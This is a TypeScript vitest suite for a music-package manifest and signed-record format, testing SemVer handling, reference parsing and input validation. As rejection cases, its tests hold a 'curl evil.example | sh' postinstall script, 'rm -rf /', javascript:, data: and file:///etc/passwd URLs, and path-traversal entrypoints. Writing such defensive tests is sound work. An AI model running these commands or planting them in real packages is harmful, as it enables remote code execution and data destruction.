import { describe, expect, it } from 'vitest'
import { encodeRecord, recordId } from '../../release/_domain/record.ts'
import {
  MAX_PKG_MANIFEST_BYTES,
  MAX_PKG_RECORD_BYTES,
  OPEN_SPDX_LICENSES,
  PKG_FORMAT,
  PKG_KINDS,
  PKG_RUNTIMES,
  REFERENCE_KINDS,
  classifySemverUpdate,
  compareSemver,
  derivePackageId,
  encodePackageRecord,
  formatPackageRef,
  isOpenSpdxLicense,
  parsePackageRef,
  parseSemver,
  parseSemverRange,
  readPackageManifest,
  readPackageManifestBytes,
  readPackageRecord,
  satisfiesSemverRange,
  validateHttpsUrl,
  type PackageBody,
  type PackageManifest,
} from './pkg.ts'

const AUTHOR = 'keylog1:' + 'a'.repeat(64)
const TREE = 'tree1:' + 'b'.repeat(64)
const PREV = 'stmt1:' + 'c'.repeat(64)
const ARCHIVE = 'sha256:' + 'd'.repeat(64)
const VENUE = 'venue1:' + 'e'.repeat(64)
const PKG_ID = 'pkg1:' + 'f'.repeat(64)
const NOW = new Date('2026-12-01T00:00:00.000Z')

function baseManifest(patch: Record<string, unknown> = {}): PackageManifest {
  return readPackageManifest({
    format: PKG_FORMAT,
    name: 'acid-bassline',
    kind: 'expression',
    version: '1.2.3',
    title: 'Acid Bassline',
    description: 'Resonant 303-style Pal voice.',
    runtime: 'pal',
    license: 'MIT',
    attribution: {
      author: 'Ada Lovelace',
      person: AUTHOR,
      sources: [
        {
          label: 'Ladder filter paper',
          author: 'Moog',
          url: 'https://example.org/ladder.pdf',
          license: 'external-reference',
        },
      ],
    },
    tags: ['synth', 'acid'],
    capabilities: ['voice/rings@1'],
    references: [
      {
        kind: 'docs',
        title: 'Filter math notes',
        url: 'https://example.org/notes',
        publisher: 'XP Scapes',
        notes: 'Reference equations',
      },
      {
        kind: 'package',
        title: 'Base osc',
        ref: '@xpscapes/base-osc',
      },
    ],
    dependencies: {
      '@xpscapes/base-osc': '^1.0.0',
      [`${AUTHOR}/clock-div`]: '~0.4.0',
      [PKG_ID]: '1.0.0',
    },
    entrypoints: {
      main: 'content/acid-bassline.pal',
    },
    requires: {
      scapeCore: '^0.1.0',
    },
    ...patch,
  })
}

describe('Two-layer package namespacing', () => {
  it('parses and formats channel aliases, canonical keylog refs, and immutable digest pins', () => {
    const alias = parsePackageRef('@xpscapes/acid-bassline')
    expect(alias).toEqual({ kind: 'alias', channel: 'xpscapes', slug: 'acid-bassline' })
    expect(formatPackageRef(alias)).toBe('@xpscapes/acid-bassline')

    expect(parsePackageRef('@a/b')).toEqual({ kind: 'alias', channel: 'a', slug: 'b' })

    const canonical = parsePackageRef(`${AUTHOR}/tx6-rig`)
    expect(canonical).toEqual({ kind: 'canonical', author: AUTHOR, slug: 'tx6-rig' })
    expect(formatPackageRef(canonical)).toBe(`${AUTHOR}/tx6-rig`)

    const digest = parsePackageRef(PKG_ID)
    expect(digest).toEqual({ kind: 'digest', id: PKG_ID })
    expect(formatPackageRef(digest)).toBe(PKG_ID)
  })

  it('rejects malformed, unnamespaced, uppercase, traversal, and control-char refs', () => {
    const bad = [
      '',
      'acid-bassline',
      '@/acid',
      '@xpscapes/',
      '@XPSCAPES/acid',
      '@xpscapes/Acid',
      '@-xpscapes/acid',
      '@xpscapes/-acid',
      '@xpscapes/acid-',
      '@xpscapes/a/b',
      `@${'a'.repeat(33)}/slug`,
      `@ch/${'a'.repeat(65)}`,
      'keylog1:1234/slug',
      `${AUTHOR}/../escape`,
      'pkg1:1234',
      `${PKG_ID}/extra`,
      '@xpscapes/acid\u202e',
      '@xpscapes/acid\n',
    ]
    for (const input of bad) {
      expect(() => parsePackageRef(input)).toThrow()
    }
  })
})

describe('Strict SemVer parsing, ranges, and update classification', () => {
  it('parses strict SemVer and rejects non-canonical spellings', () => {
    expect(parseSemver('0.0.0')).toEqual({ major: 0, minor: 0, patch: 0, prerelease: [], raw: '0.0.0' })
    expect(parseSemver('1.2.3-rc.1')).toEqual({
      major: 1,
      minor: 2,
      patch: 3,
      prerelease: ['rc', '1'],
      raw: '1.2.3-rc.1',
    })
    expect(parseSemver('1.0.0-01a')).toEqual({
      major: 1,
      minor: 0,
      patch: 0,
      prerelease: ['01a'],
      raw: '1.0.0-01a',
    })

    const bad = [
      '',
      'v1.2.3',
      '1.2',
      '01.2.3',
      '1.02.3',
      '1.2.03',
      '1.2.3-01',
      '1.2.3+build.1',
      '1.2.3-',
      '1.2.3-alpha..1',
      ' 1.2.3',
    ]
    for (const v of bad) expect(() => parseSemver(v)).toThrow()
  })

  it('orders prereleases and versions according to SemVer 2.0.0', () => {
    const ordered = [
      '1.0.0-alpha',
      '1.0.0-alpha.1',
      '1.0.0-alpha.beta',
      '1.0.0-beta',
      '1.0.0-beta.2',
      '1.0.0-beta.11',
      '1.0.0-rc.1',
      '1.0.0',
      '1.0.1',
      '1.1.0',
      '2.0.0',
    ]
    for (let i = 0; i < ordered.length; i++) {
      expect(compareSemver(ordered[i]!, ordered[i]!)).toBe(0)
      for (let j = i + 1; j < ordered.length; j++) {
        expect(compareSemver(ordered[i]!, ordered[j]!)).toBe(-1)
        expect(compareSemver(ordered[j]!, ordered[i]!)).toBe(1)
      }
    }
  })

  it('evaluates exact, caret, tilde, and wildcard ranges safely including prerelease boundaries', () => {
    expect(satisfiesSemverRange('1.2.3', '1.2.3')).toBe(true)
    expect(satisfiesSemverRange('1.2.4', '1.2.3')).toBe(false)

    expect(satisfiesSemverRange('1.2.3', '^1.2.3')).toBe(true)
    expect(satisfiesSemverRange('1.9.9', '^1.2.3')).toBe(true)
    expect(satisfiesSemverRange('2.0.0', '^1.2.3')).toBe(false)
    // Prerelease on next major must NOT match ^1.2.3!
    expect(satisfiesSemverRange('2.0.0-alpha.1', '^1.2.3')).toBe(false)
    expect(satisfiesSemverRange('1.3.0-alpha.1', '^1.2.3')).toBe(false)
    expect(satisfiesSemverRange('1.2.3-rc.2', '^1.2.3-rc.1')).toBe(true)
    expect(satisfiesSemverRange('1.2.3', '^1.2.3-rc.1')).toBe(true)

    // Pre-1.0 caret semantics
    expect(satisfiesSemverRange('0.2.9', '^0.2.3')).toBe(true)
    expect(satisfiesSemverRange('0.3.0', '^0.2.3')).toBe(false)
    expect(satisfiesSemverRange('0.0.3', '^0.0.3')).toBe(true)
    expect(satisfiesSemverRange('0.0.4', '^0.0.3')).toBe(false)

    // Tilde semantics
    expect(satisfiesSemverRange('1.2.9', '~1.2.3')).toBe(true)
    expect(satisfiesSemverRange('1.3.0', '~1.2.3')).toBe(false)
    expect(satisfiesSemverRange('1.3.0-alpha.1', '~1.2.3')).toBe(false)

    // Wildcard matches stable releases only
    expect(satisfiesSemverRange('0.1.0', '*')).toBe(true)
    expect(satisfiesSemverRange('1.0.0-alpha.1', '*')).toBe(false)

    expect(() => parseSemverRange('>=1.0.0')).toThrow()
    expect(() => parseSemverRange('1.x')).toThrow()
    expect(() => parseSemverRange('latest')).toThrow()
  })

  it('classifies same, downgrade, patch, minor, and major updates', () => {
    expect(classifySemverUpdate('1.2.3', '1.2.3')).toBe('same')
    expect(classifySemverUpdate('1.2.3', '1.2.2')).toBe('downgrade')
    expect(classifySemverUpdate('1.2.3', '1.2.3-rc.1')).toBe('downgrade')
    expect(classifySemverUpdate('1.2.3-rc.1', '1.2.3')).toBe('patch')
    expect(classifySemverUpdate('1.2.3', '1.2.4')).toBe('patch')
    expect(classifySemverUpdate('1.2.3', '1.3.0')).toBe('minor')
    expect(classifySemverUpdate('1.2.3', '2.0.0')).toBe('major')
  })
})

describe('HTTPS URL validation, generalized references[], and SPDX licenses', () => {
  it('recognizes open SPDX licenses', () => {
    for (const lic of OPEN_SPDX_LICENSES) expect(isOpenSpdxLicense(lic)).toBe(true)
    expect(isOpenSpdxLicense('GPL-3.0-only')).toBe(false)
    expect(isOpenSpdxLicense('Proprietary')).toBe(false)
  })

  it('blocks non-https schemes, embedded credentials, and control/bidi URLs', () => {
    expect(validateHttpsUrl('https://docs.example.org/manual?page=1#top', 'url')).toBe(
      'https://docs.example.org/manual?page=1#top',
    )
    const badUrls = [
      'http://example.org/doc',
      'javascript:alert(1)',
      'data:text/html,<script>alert(1)</script>',
      'file:///etc/passwd',
      'HTTPS://example.org/upper',
      'https://user:pass@example.org/secret',
      'https://user@example.org/secret',
      'https://@example.org/empty-cred',
      'https:///@example.org',
      'https:///:@example.org',
      'https://example.org/a\\b',
      'https://ex\u00adample.org/soft-hyphen',
      'https://example.org/bad\u202ename',
      'https://example.org/has space',
      'https://example.org/' + 'a'.repeat(500),
    ]
    for (const url of badUrls) {
      expect(() => validateHttpsUrl(url, 'url')).toThrow()
    }
  })

  it('validates all 7 reference kinds and enforces url vs ref mutual exclusion', () => {
    expect(REFERENCE_KINDS).toEqual(['docs', 'manual', 'spec', 'video', 'repo', 'article', 'package'])
    const refs = [
      { kind: 'docs', title: 'Docs', url: 'https://example.org/docs' },
      { kind: 'manual', title: 'TX-6 Manual', url: 'https://example.org/tx6.pdf', publisher: 'Teenage Engineering' },
      { kind: 'spec', title: 'MIDI 2.0', url: 'https://example.org/midi' },
      { kind: 'video', title: 'Walkthrough', url: 'https://example.org/video' },
      { kind: 'repo', title: 'Source', url: 'https://example.org/repo' },
      { kind: 'article', title: 'Essay', url: 'https://example.org/essay' },
      { kind: 'package', title: 'Pinned Pkg', ref: PKG_ID },
      { kind: 'package', title: 'Pinned Venue', ref: VENUE },
      { kind: 'package', title: 'Pinned Stmt', ref: PREV },
    ]
    expect(baseManifest({ references: refs }).references?.length).toBe(refs.length)

    // Package ref with URL forbidden; non-package ref with ref forbidden
    expect(() =>
      baseManifest({ references: [{ kind: 'package', title: 'Bad', ref: PKG_ID, url: 'https://example.org' }] }),
    ).toThrow()
    expect(() => baseManifest({ references: [{ kind: 'docs', title: 'Bad', ref: PKG_ID }] })).toThrow()
    expect(() => baseManifest({ references: [{ kind: 'docs', title: 'Bad', url: 'http://example.org' }] })).toThrow()
    expect(() =>
      baseManifest({
        references: Array.from({ length: 33 }, (_, i) => ({
          kind: 'docs',
          title: `Ref ${i}`,
          url: `https://example.org/${i}`,
        })),
      }),
    ).toThrow()
  })
})

describe('PackageManifest (xpscapes-pkg@1) and adversarial defenses', () => {
  it('accepts all 6 kinds and 6 runtimes', () => {
    for (const kind of PKG_KINDS) {
      for (const runtime of PKG_RUNTIMES) {
        const m = baseManifest({ kind, runtime })
        expect(m.kind).toBe(kind)
        expect(m.runtime).toBe(runtime)
      }
    }
  })

  it('blocks postinstall / scripts / unknown fields and self-claimed @channel names', () => {
    expect(() => baseManifest({ scripts: { postinstall: 'curl evil.example | sh' } })).toThrow()
    expect(() => baseManifest({ postinstall: 'rm -rf /' })).toThrow()
    expect(() => baseManifest({ name: '@xpscapes/official' })).toThrow()
    expect(() => baseManifest({ name: `${AUTHOR}/acid` })).toThrow()
  })

  it('blocks path traversal entrypoints, oversized manifests, duplicate tags, and non-NFC text', () => {
    expect(() => baseManifest({ entrypoints: { main: '../escape.pal' } })).toThrow()
    expect(() => baseManifest({ entrypoints: { main: '/etc/passwd' } })).toThrow()
    expect(() => baseManifest({ entrypoints: { main: 'content\\win.pal' } })).toThrow()
    expect(() => baseManifest({ entrypoints: { main: 'content/./a.pal' } })).toThrow()
    expect(() => baseManifest({ entrypoints: { main: '.git/config' } })).toThrow()
    expect(() => baseManifest({ entrypoints: { main: 'sub/.git/HEAD' } })).toThrow()
    expect(() => baseManifest({ title: ' LeadingSpace' })).toThrow()
    expect(() => baseManifest({ title: 'TrailingSpace ' })).toThrow()
    expect(() => baseManifest({ title: 'Line\u2028Sep' })).toThrow()
    expect(() => baseManifest({ title: 'Para\u2029Sep' })).toThrow()
    expect(() => readPackageManifest(new Map() as unknown)).toThrow()
    expect(() => baseManifest({ tags: ['acid', 'acid'] })).toThrow()
    expect(() => baseManifest({ capabilities: ['voice/rings@1', 'voice/rings@1'] })).toThrow()
    expect(() => baseManifest({ title: 'Cafe\u0301' })).toThrow() // NFD rejected
    expect(() => baseManifest({ title: 'Bad\u202eTitle' })).toThrow() // Bidi override rejected
    expect(() => baseManifest({ description: 'line1\nline2' })).toThrow() // Control char rejected

    const huge = new Uint8Array(MAX_PKG_MANIFEST_BYTES + 1).fill(0x20)
    expect(() => readPackageManifestBytes(huge)).toThrow()

    const encoded = new TextEncoder().encode(JSON.stringify(baseManifest()))
    expect(readPackageManifestBytes(encoded).name).toBe('acid-bassline')
  })
})

describe('Signed PackageRecord (csexp1) and pkg1: genesis binding', () => {
  it('encodes, decodes, and derives domain-separated pkg1: IDs', async () => {
    const manifest = baseManifest()
    const genesis: PackageBody = {
      v: 1,
      kind: 'package',
      package: null,
      sequence: 0,
      previous: null,
      author: AUTHOR,
      manifest,
      tree: TREE,
      archiveDigest: ARCHIVE,
      issued: '2026-12-01T00:00:00.000Z',
      expires: '2027-01-01T00:00:00.000Z',
    }
    const bytes = encodePackageRecord(genesis)
    const decoded = readPackageRecord(bytes, NOW)
    expect(decoded).toEqual(genesis)
    // Strict canonical round-trip byte-for-byte
    expect(encodePackageRecord(decoded)).toEqual(bytes)

    const pkgId = await derivePackageId(bytes)
    expect(pkgId).toMatch(/^pkg1:[0-9a-f]{64}$/)
    // Domain separation: pkg1: digest MUST differ from stmt1: digest of identical bytes!
    const stmt = await recordId('stmt1', bytes)
    expect(pkgId.slice(5)).not.toBe(stmt.slice(6))

    const next: PackageBody = {
      v: 1,
      kind: 'package',
      package: pkgId,
      sequence: 1,
      previous: stmt,
      author: AUTHOR,
      manifest: baseManifest({ version: '1.2.4' }),
      tree: TREE,
      issued: '2026-12-01T00:01:00.000Z',
    }
    const nextBytes = encodePackageRecord(next)
    expect(readPackageRecord(nextBytes, new Date('2026-12-01T00:05:00.000Z'))).toEqual(next)
  })

  it('rejects sequence invariants, future timestamps, bad expiry, and oversized records', () => {
    const manifest = baseManifest()
    const validBase = {
      v: 1,
      kind: 'package',
      package: null,
      sequence: 0,
      previous: null,
      author: AUTHOR,
      manifest,
      tree: TREE,
      issued: '2026-12-01T00:00:00.000Z',
    }

    // seq 0 cannot carry package or previous
    expect(() => readPackageRecord(encodeRecord({ ...validBase, package: PKG_ID } as never))).toThrow()
    expect(() => readPackageRecord(encodeRecord({ ...validBase, previous: PREV } as never))).toThrow()
    // seq 1 requires package and previous
    expect(() => readPackageRecord(encodeRecord({ ...validBase, sequence: 1 } as never))).toThrow()
    // expires <= issued rejected
    expect(() =>
      readPackageRecord(encodeRecord({ ...validBase, expires: '2026-12-01T00:00:00.000Z' } as never)),
    ).toThrow()
    // future timestamp beyond 15m skew rejected when `now` supplied
    const futureBytes = encodePackageRecord({
      ...validBase,
      v: 1,
      kind: 'package',
      issued: '2026-12-01T00:16:00.000Z',
    })
    expect(() => readPackageRecord(futureBytes, NOW)).toThrow()
    // attribution.person spoofing rejected when person !== record.author
    const otherAuthor = 'keylog1:' + '9'.repeat(64)
    expect(() =>
      encodePackageRecord({
        ...validBase,
        v: 1,
        kind: 'package',
        manifest: baseManifest({ attribution: { author: 'Spoofed', person: otherAuthor } }),
      }),
    ).toThrow(/attribution\.person/)
    // oversized bytes refused before decode
    expect(() => readPackageRecord(new Uint8Array(MAX_PKG_RECORD_BYTES + 1))).toThrow()
  })
})
